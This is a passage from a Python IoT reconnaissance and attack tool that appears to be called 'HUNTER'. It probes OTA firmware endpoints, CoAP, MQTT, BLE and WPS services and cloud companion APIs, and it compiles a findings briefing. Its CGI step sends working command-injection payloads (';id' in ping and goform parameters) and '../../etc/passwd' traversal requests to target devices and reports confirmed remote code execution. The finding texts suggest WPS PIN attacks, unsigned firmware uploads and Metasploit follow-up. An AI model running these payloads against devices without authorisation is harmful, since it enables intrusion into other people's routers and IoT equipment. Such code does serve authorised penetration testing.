                        "OTA Update Endpoint",
                        f"Firmware update endpoint found: {base}{path} (HTTP {code}). "
                        "Test: upload unsigned/malicious firmware; check TLS verification; "
                        "test downgrade to older vulnerable version.",
                        f"{base}{path}",
                    ))

            # Check if firmware update uses HTTP (unencrypted)
            for path in ota_paths[:4]:
                if port == 80:
                    resp_plain = _run(
                        f"curl -sk -o /dev/null -w '%{{http_code}}' --max-time 6 'http://{ip}:{port}{path}' 2>/dev/null",
                        timeout=10,
                    )
                    if resp_plain.strip().rstrip("'") in ("200", "301", "302"):
                        findings.append(_finding(
                            CRITICAL,
                            "OTA Update over HTTP (No TLS)",
                            f"Firmware update endpoint served over plaintext HTTP — MitM downgrade attack possible",
                            f"http://{ip}:{port}{path}",
                        ))

        return findings

    def _step7_ota_firmware(self, firmware_path: str) -> list[dict]:
        findings: list[dict] = []
        raw = _read_file(firmware_path)
        if not raw:
            return findings

        # Look for OTA update URLs in firmware strings
        urls = re.findall(r'http://[^\s"\'<>\x00-\x1f]{8,}(?:update|firmware|ota|upgrade)[^\s"\'<>\x00-\x1f]*', raw)
        for url in set(urls):
            findings.append(_finding(
                HIGH,
                "OTA Update URL (HTTP)",
                f"Firmware contains plaintext HTTP OTA update URL: {url}",
                firmware_path,
            ))

        https_urls = re.findall(r'https://[^\s"\'<>\x00-\x1f]{8,}(?:update|firmware|ota|upgrade)[^\s"\'<>\x00-\x1f]*', raw)
        for url in set(https_urls):
            findings.append(_finding(
                INFO,
                "OTA Update URL (HTTPS)",
                f"Firmware contains HTTPS OTA update URL: {url} — verify cert pinning",
                firmware_path,
            ))

        # Certificate pinning bypass patterns
        no_verify = re.findall(r'(?:SSL_VERIFY_NONE|verify=False|CURLOPT_SSL_VERIFYPEER.*0|cacert\s*=\s*["\']?\s*["\'])', raw)
        if no_verify:
            findings.append(_finding(
                CRITICAL,
                "OTA: TLS Certificate Verification Disabled",
                f"Firmware disables TLS verification ({len(no_verify)} occurrence(s)) — MitM possible for OTA",
                firmware_path,
            ))

        return findings

    # -- [8/10] BLE / RF / CoAP wireless protocols --------------------------

    def _step8_wireless_protocols(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        open_ports = {svc["port"] for svc in services}

        # CoAP (port 5683 UDP)
        if 5683 in open_ports:
            coap_out = _run(
                f'coap-client -m get "coap://{ip}/.well-known/core" 2>&1' if _cmd_exists("coap-client")
                else f'nmap -sU -p 5683 --script coap-resources {ip} 2>/dev/null',
                timeout=20,
            )
            if coap_out and ("</>" in coap_out or "coap" in coap_out.lower()):
                findings.append(_finding(
                    HIGH,
                    "CoAP: Resources Enumerated",
                    f"CoAP resource discovery succeeded — resources: {coap_out[:300]}. "
                    "Test unauthenticated GET/PUT on all discovered resources.",
                    f"{ip}:5683/udp",
                ))
            else:
                findings.append(_finding(
                    MEDIUM,
                    "CoAP Port Open",
                    "CoAP (UDP 5683) is open — manual testing with coap-client recommended.",
                    f"{ip}:5683/udp",
                ))

        # MQTT with TLS (8883) — check cert validity
        if 8883 in open_ports:
            mqtt_tls_out = _run(
                f'openssl s_client -connect {ip}:8883 -servername {ip} </dev/null 2>&1',
                timeout=12,
            )
            if "self signed" in mqtt_tls_out.lower() or "unable to verify" in mqtt_tls_out.lower():
                findings.append(_finding(
                    MEDIUM,
                    "MQTT-TLS: Self-Signed Certificate",
                    "MQTT over TLS uses self-signed/unverifiable certificate — clients may skip verification",
                    f"{ip}:8883",
                ))

        # Bluetooth — if hcitool available (Linux with BT adapter)
        if _cmd_exists("hcitool"):
            bt_out = _run(f"timeout 10 hcitool lescan 2>&1 | head -20", timeout=15)
            if bt_out and ("LE" in bt_out or ":" in bt_out):
                findings.append(_finding(
                    MEDIUM,
                    "BLE Devices Nearby",
                    f"BLE scan discovered nearby devices: {bt_out[:300]}. "
                    "Use gatttool/bluetoothctl to enumerate GATT services — "
                    "test unauthenticated characteristic reads/writes.",
                    "BLE",
                ))

        # Zigbee / Z-Wave indicator via nmap
        zigbee_ports = {4900, 9099, 8765, 34567}
        exposed = open_ports & zigbee_ports
        if exposed:
            findings.append(_finding(
                MEDIUM,
                "IoT Protocol Port",
                f"Ports {exposed} open — potential Zigbee/Z-Wave controller or hub API. "
                "Enumerate with zigpy or Z-Wave PC Controller.",
                ip,
            ))

        # WPS / Wi-Fi related management
        if _cmd_exists("wash"):
            wash_out = _run(f"timeout 10 wash -i wlan0 2>&1 | head -10", timeout=15)
            if wash_out and "BSSID" in wash_out:
                findings.append(_finding(
                    HIGH,
                    "WPS Enabled Networks Nearby",
                    f"WPS-enabled access points detected: {wash_out[:200]}. Use reaver for WPS PIN attack.",
                    "Wi-Fi",
                ))

        log(f"Wireless/BLE/CoAP: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [9/10] Cloud companion API -----------------------------------------

    def _step9_cloud_companion(self, target: str, recon: dict) -> list[dict]:
        findings: list[dict] = []

        # Extract domain/brand from firmware strings or web findings
        brand_candidates: list[str] = []
        for finding in recon.get("web_findings", []):
            detail = finding.get("detail", "")
            m = re.search(r"(?:title|brand|app)[^\w]*([\w]{3,20})", detail, re.IGNORECASE)
            if m:
                brand_candidates.append(m.group(1).lower())

        for finding in recon.get("firmware_findings", []):
            detail = finding.get("detail", "")
            domain_m = re.findall(r"[\w-]{3,20}\.(?:com|net|io|cloud)", detail)
            brand_candidates.extend(domain_m)

        # Also try strings from firmware
        brand_candidates = list(dict.fromkeys(brand_candidates))[:5]

        # Probe common cloud companion API patterns
        companion_patterns = [
            "https://api.{brand}.com/v1/devices",
            "https://{brand}.api.io/devices",
            "https://cloud.{brand}.com/api/devices",
            "https://{brand}-api.com/devices",
        ]

        for brand in brand_candidates:
            for pattern in companion_patterns:
                url = pattern.format(brand=brand)
                resp = _run(
                    f'curl -sk -o /dev/null -w "%{{http_code}}" --max-time 6 "{url}" 2>/dev/null',
                    timeout=10,
                )
                code = resp.strip().strip('"')
                if code in ("200", "401", "403"):
                    findings.append(_finding(
                        HIGH if code == "200" else MEDIUM,
                        "Cloud API Discovered",
                        f"Cloud companion API endpoint found: {url} (HTTP {code}). "
                        "Test: unauthenticated device listing, IDOR (change device ID), "
                        "API key brute-force, rate limiting bypass.",
                        url,
                    ))

        # Check for hardcoded API endpoints in firmware
        fw_path = target if os.path.isfile(target) else ""
        if fw_path:
            raw = _read_file(fw_path)
            if raw:
                api_urls = re.findall(r'https?://[\w.-]{6,50}/(?:api|v\d|device|cloud)[^\s"\'<>\x00-\x1f]{0,60}', raw)
                for url in set(api_urls)[:20]:
                    findings.append(_finding(
                        MEDIUM,
                        "Hardcoded Cloud API URL",
                        f"Firmware contains cloud API URL: {url} — test for IDOR, auth bypass, info disclosure",
                        fw_path,
                    ))

        log(f"Cloud companion API: {len(findings)} finding(s).", level="ok")
        return findings

    # -- [10/10] CGI / admin panel extended ---------------------------------

    def _step10_cgi_admin(self, ip: str, services: list[dict]) -> list[dict]:
        findings: list[dict] = []
        open_ports = {svc["port"] for svc in services}
        web_ports  = [p for p in open_ports if p in (80, 443, 8080, 8443, 8000, 8888, 8001, 8181)]

        cgi_cmdi_paths = [
            "/cgi-bin/ping.cgi?ip=127.0.0.1;id",
            "/cgi-bin/diagnostic.cgi?host=127.0.0.1%3Bid",
            "/cgi-bin/admin.cgi?cmd=id",
            "/cgi-bin/system.cgi?action=reboot&cmd=id",
            "/goform/execCommand?cmd=id",
            "/goform/formSysCmd?sysCmd=id&submit-url=/syscmd.asp",
            "/apply.cgi?submit_button=Ping&action=Apply&ttcp_num=2&ttcp_size=32&ttcp_ip=;id",
            "/tools_dhcp.cgi?message=%3Bid",
        ]

        rce_keywords = ["uid=", "gid=", "root", "www-data", "nobody", "daemon"]

        for port in web_ports:
            scheme = "https" if port in (443, 8443) else "http"
            base   = f"{scheme}://{ip}:{port}"

            for path in cgi_cmdi_paths:
                url = f"{base}{path}"
                resp = _run(
                    f"curl -sk --max-time 6 '{url}' 2>/dev/null",
                    timeout=10,
                )
                if any(kw in resp for kw in rce_keywords):
                    findings.append(_finding(
                        CRITICAL,
                        "CGI: Remote Code Execution",
                        f"Command injection confirmed — output: {resp[:200]}",
                        url,
                    ))
                    log(f"RCE CONFIRMED: {url}", level="ok")

            # Path traversal in CGI params
            traversal_tests = [
                f"/cgi-bin/download.cgi?file=../../../../etc/passwd",
                f"/cgi-bin/read.cgi?path=../../../../etc/passwd",
                f"/cgi-bin/config.cgi?config=../../etc/passwd",
                f"/download.cgi?filename=../../../etc/passwd",
            ]
            for path in traversal_tests:
                url = f"{base}{path}"
                resp = _run(
                    f"curl -sk --max-time 6 '{url}' 2>/dev/null",
                    timeout=10,
                )
                if "root:x:" in resp or "bin:x:" in resp:
                    findings.append(_finding(
                        CRITICAL,
                        "CGI: Path Traversal / LFI",
                        f"/etc/passwd readable via CGI path traversal",
                        url,
                    ))

            # Admin panel backup / config file exposure
            backup_paths = [
                "/backup.tar.gz", "/config.bin", "/config.xml",
                "/cgi-bin/config.bin", "/system.cfg", "/nvram.cfg",
                "/settings.dat", "/router.db", "/export.cfg",
            ]
            for path in backup_paths:
                url = f"{base}{path}"
                code = _run(
                    f"curl -sk -o /dev/null -w '%{{http_code}}' --max-time 6 '{url}' 2>/dev/null",
                    timeout=10,
                )
                code = code.strip().rstrip("'")
                if code == "200":
                    findings.append(_finding(
                        HIGH,
                        "Config / Backup File Exposed",
                        f"Configuration or backup file accessible without auth: {url}",
                        url,
                    ))

        log(f"CGI/admin extended: {len(findings)} finding(s).", level="ok")
        return findings

    # ------------------------------------------------------------------
    # Briefing
    # ------------------------------------------------------------------

    def build_briefing(self, recon: dict) -> str:
        target      = recon.get("target", "unknown")
        device_type = recon.get("device_type", "unknown")
        services    = recon.get("services", [])
        findings    = recon.get("all_findings", [])
        cves        = recon.get("cves", [])

        sev_counts: dict[str, int] = {CRITICAL: 0, HIGH: 0, MEDIUM: 0, LOW: 0, INFO: 0}
        for f in findings:
            s = f.get("severity", INFO)
            sev_counts[s] = sev_counts.get(s, 0) + 1

        lines: list[str] = [
            "# HUNTER — IoT / Hardware Recon Briefing",
            "",
            f"**Target:** {target}",
            f"**Device type:** {device_type}",
            "",
        ]

        if services:
            lines += [
                "## Open Services",
                "| Port | Protocol | Service | Version |",
                "|------|----------|---------|---------|",
            ]
            for svc in services[:20]:
                lines.append(
                    f"| {svc.get('port')} | {svc.get('protocol')} "
                    f"| {svc.get('service')} | {svc.get('product','')} {svc.get('version','')} |"
                )
            lines.append("")

        lines += [
            "## Severity Summary",
            f"- CRITICAL : {sev_counts[CRITICAL]}",
            f"- HIGH     : {sev_counts[HIGH]}",
            f"- MEDIUM   : {sev_counts[MEDIUM]}",
            f"- LOW      : {sev_counts[LOW]}",
            "",
            "## Findings",
        ]

        for sev in (CRITICAL, HIGH, MEDIUM, LOW, INFO):
            sev_findings = [f for f in findings if f.get("severity") == sev]
            if not sev_findings:
                continue
            lines.append(f"\n### {sev}")
            for f in sev_findings:
                cat = f.get("category", "")
                loc = f.get("location", "")
                det = f.get("detail", "")
                lines.append(f"- **[{cat}]** `{loc}` — {det}")

        if cves:
            lines += ["", "## Known CVEs"]
            for f in cves:
                lines.append(f"- **{f.get('category','')}** — {f.get('detail','')[:200]}")

        auth_f = recon.get("auth_bypass_findings", [])
        ota_f  = recon.get("ota_findings", [])
        wl_f   = recon.get("wireless_findings", [])
        ca_f   = recon.get("cloud_api_findings", [])
        cgi_f  = recon.get("cgi_findings", [])

        if auth_f:
            lines += ["", "## Authentication Bypass"]
            for f in auth_f:
                lines.append(f"- **[{f.get('severity')}] {f.get('category')}** `{f.get('location')}` — {f.get('detail')}")

        if ota_f:
            lines += ["", "## OTA Update Security"]
            for f in ota_f:
                lines.append(f"- **[{f.get('severity')}] {f.get('category')}** — {f.get('detail')[:200]}")

        if wl_f:
            lines += ["", "## Wireless / BLE / CoAP"]
            for f in wl_f:
                lines.append(f"- **[{f.get('severity')}] {f.get('category')}** `{f.get('location')}` — {f.get('detail')[:200]}")

        if ca_f:
            lines += ["", "## Cloud Companion API"]
            for f in ca_f:
                lines.append(f"- **[{f.get('severity')}] {f.get('category')}** `{f.get('location')}` — {f.get('detail')[:200]}")

        if cgi_f:
            lines += ["", "## CGI / Admin Panel Extended"]
            for f in cgi_f:
                lines.append(f"- **[{f.get('severity')}] {f.get('category')}** `{f.get('location')}` — {f.get('detail')[:200]}")

        lines += [
            "",
            "## Tool Coverage",
            f"- Services found       : {len(services)}",
            f"- Web findings         : {len(recon.get('web_findings', []))}",
            f"- Firmware findings    : {len(recon.get('firmware_findings', []))}",
            f"- Protocol findings    : {len(recon.get('protocol_findings', []))}",
            f"- CVEs found           : {len(cves)}",
            f"- Auth bypass findings : {len(auth_f)}",
            f"- OTA findings         : {len(ota_f)}",
            f"- Wireless findings    : {len(wl_f)}",
            f"- Cloud API findings   : {len(ca_f)}",
            f"- CGI/admin findings   : {len(cgi_f)}",
            "",
            "## Suggested Next Steps",
            "1. Test any Telnet/FTP services with default credentials immediately.",
            "2. Download full firmware from vendor site and run binwalk extraction.",
            "3. For MQTT — subscribe to all topics '#' to map device state.",
            "4. For RTSP — attempt stream access without credentials.",
            "5. Cross-reference discovered CVEs with exploit-db / Metasploit modules.",
            "6. Check for UPnP port-forwarding vulnerabilities.",
            "7. Test OTA update endpoints for unsigned firmware acceptance.",
            "8. Probe cloud companion API for IDOR and auth bypass.",
            "9. Run CGI parameter fuzzing for command injection.",
        ]

        return "\n".join(lines)
